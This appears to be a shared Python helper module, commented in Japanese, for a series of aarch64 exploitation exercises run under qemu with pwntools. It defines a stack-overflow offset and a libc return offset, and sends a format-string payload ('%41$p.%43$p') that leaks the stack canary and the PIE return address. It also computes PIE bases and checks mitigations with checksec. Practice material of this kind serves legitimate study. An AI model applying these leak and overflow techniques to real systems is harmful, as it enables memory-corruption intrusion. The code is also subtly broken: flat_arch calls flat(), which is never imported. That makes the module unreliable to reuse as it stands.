"""aarch64 の各段階で共有する道具（定数・起動・checksec・リーク）。"""
import json
import subprocess
import sys

import fmtpayload

from pwn import asm, context, ELF, PIPE, p16, p32, p64, log

# process は aarch64qemu 経由（x86_64 ホストでは qemu-aarch64 越しに起動する）
from aarch64qemu import LIBC_PATH, guest_base, libc_base, libc_elf, process, spawn  # noqa: F401

# **グローバルの arch は書き換えない**（理由は levels_x64/common.py の同じ注記）。
# アセンブルする側が `with context.local(arch="aarch64", os="linux")` で囲む。
context.log_level = "info"

OFFSET = 264        # buf 256 + main の保存 x29 8
WS = b"\x09\x0a\x0b\x0c\x0d\x20"

# hello_aarch64_read の buf+288 に残っている libc の戻り先の、libc 先頭からのオフセット。
# この箱の libc（Ubuntu 26.04 / aarch64, libc6 相当）で実測した値で、__libc_init_first+0x9c。
# libc が変われば値も変わるので、ずれたら「libc ベースがページ境界に乗らない」で検出する。
LIBC_RET_OFF = 0x22f1c




def use_arch() -> None:
    """このアーキのグローバル `context` を設定する（段階を走らせる直前に呼ぶ）。

    import 時に設定すると、同じプロセスで別アーキを import した順でアセンブラと語長が
    入れ替わる（`no such instruction: 'svc'` / `flat()` が 4 バイトで詰める / `ROP()` が
    `pack(): number does not fit within word_size` で落ちる）。**走らせる直前に固定する**のが
    唯一 import 順に依らない置き方。呼び出しは `run_level()` の1か所。
    """
    context.clear(arch="aarch64", os="linux")
    context.log_level = "info"

def flat_arch(*args, **kw):
    """このアーキの `context` で `flat()` する（グローバルを汚さない）。

    `flat()` は int を `context.arch` の語長で詰めるので、グローバルの arch が
    `i386`（pwntools の既定）のままだと **4 バイトで詰めて壊れる**。T432 で import 時の
    `context.clear(arch=…)` をやめたときに実際に踏んだ（x64 Lv3/Lv5/Lv6/Lv21 が落ちた）。
    """
    with context.local(arch="aarch64", os="linux"):
        return flat(*args, **kw)

def clean(b: bytes) -> bool:
    """scanf("%s") に食わせられるか（空白バイトを含まないか）"""
    return not any(c in WS for c in b)


def preflight(binary: str, expect: dict) -> bool:
    """checksec で実際の緩和策を確認する。checksec が無い環境では確認をスキップする。"""
    try:
        out = subprocess.run(["checksec", "--file=" + binary, "--output=json"],
                             capture_output=True, text=True, timeout=20).stdout
        got = json.loads(out)[binary]
    except Exception as e:                     # checksec が無い / 出力が読めない
        # **fail-open にしない**（理由は levels_x64/common.py の同じ注記。T65）。
        log.failure(f"checksec で確認できない（{e}）。緩和策の突き合わせができないので FAIL にする"
                    "（apt install checksec）")
        return False

    bad = {k: (expect[k], got[k]) for k in expect if got[k] != expect[k]}
    if bad:
        for k, (want, have) in bad.items():
            log.failure(f"{binary}: {k} は {want} のはずが {have}")
        log.failure("ビルドオプションが README とずれている。make aarch64 で作り直すこと")
        return False
    log.info(f"{binary}: " + " ".join(f"{k}={got[k]}" for k in expect))
    return True


def recv_leak(io, timeout=3.0, idle=0.4):
    """生バイトのリークを1行ぶん読む（改行を区切りに使わない）。

    printf("%s\n") の出力には、漏れたアドレスのバイトがそのまま混じる。0x0a が
    入っていると recvline では途中で切れて、しかも残りがバッファに溜まって以降が
    全部ずれる。ここでは到着が止まるまで読み、末尾の改行だけ落とす。
    stdout は無バッファにしてあるので、届くタイミングも安定する。
    """
    data = io.recv(timeout=timeout)
    while True:
        more = io.recv(timeout=idle)
        if not more:
            break
        data += more
    if data.endswith(b"\n"):
        data = data[:-1]
    return data


def pie_from_ret(elf, leaked_ret):
    """戻り先のリークから PIE ベースを出す。

    戻り先は main の途中（bl vuln の次）なので、main と同じ 4KB ページにある。
    ページ番号はバイナリの main から、ページ内オフセットはリークの下位 12 ビットから
    取れるので、`main+0xC` のような決め打ちをしなくても一意に決まる。
    """
    page = elf.symbols["main"] & ~0xFFF
    return leaked_ret - (page | (leaked_ret & 0xFFF))


def leak_fmt(io):
    """同じプロセスに書式文字列を食わせて canary と PIE の戻り先を漏らす。

    位置指定で直接取れる（実測）:
      %41$p = canary (buf+256)
      %43$p = main+0xc への戻り先（x29 は %42$p）
    連番 %p を 60 個並べる必要が無いので、ペイロードは 11 バイトで済む。
    カナリアも PIE もプロセス固有なので、リークと本番は同一プロセスで行う。
    """
    io.sendline(b"%41$p.%43$p")
    line = io.recvline(timeout=3).decode(errors="replace").strip()
    try:
        canary_s, ret_s = line.split(".")
        return int(canary_s, 16), int(ret_s, 16)
    except ValueError:
        return None, None


# 段階は「落ちること」が期待の場面が多い（SIGSEGV / abort を意図的に起こす）。core を残すと
# 1本あたり 11MB が積み上がる（実測: 782 本 ＝ 7.3GB、`verify*.sh` の ulimit だけでは
# `make lv` のような単発実行が漏れる）。ここでプロセス自身の上限を下げておく。
try:
    import resource
    resource.setrlimit(resource.RLIMIT_CORE, (0, 0))
except Exception:          # 環境によっては下げられない
    pass
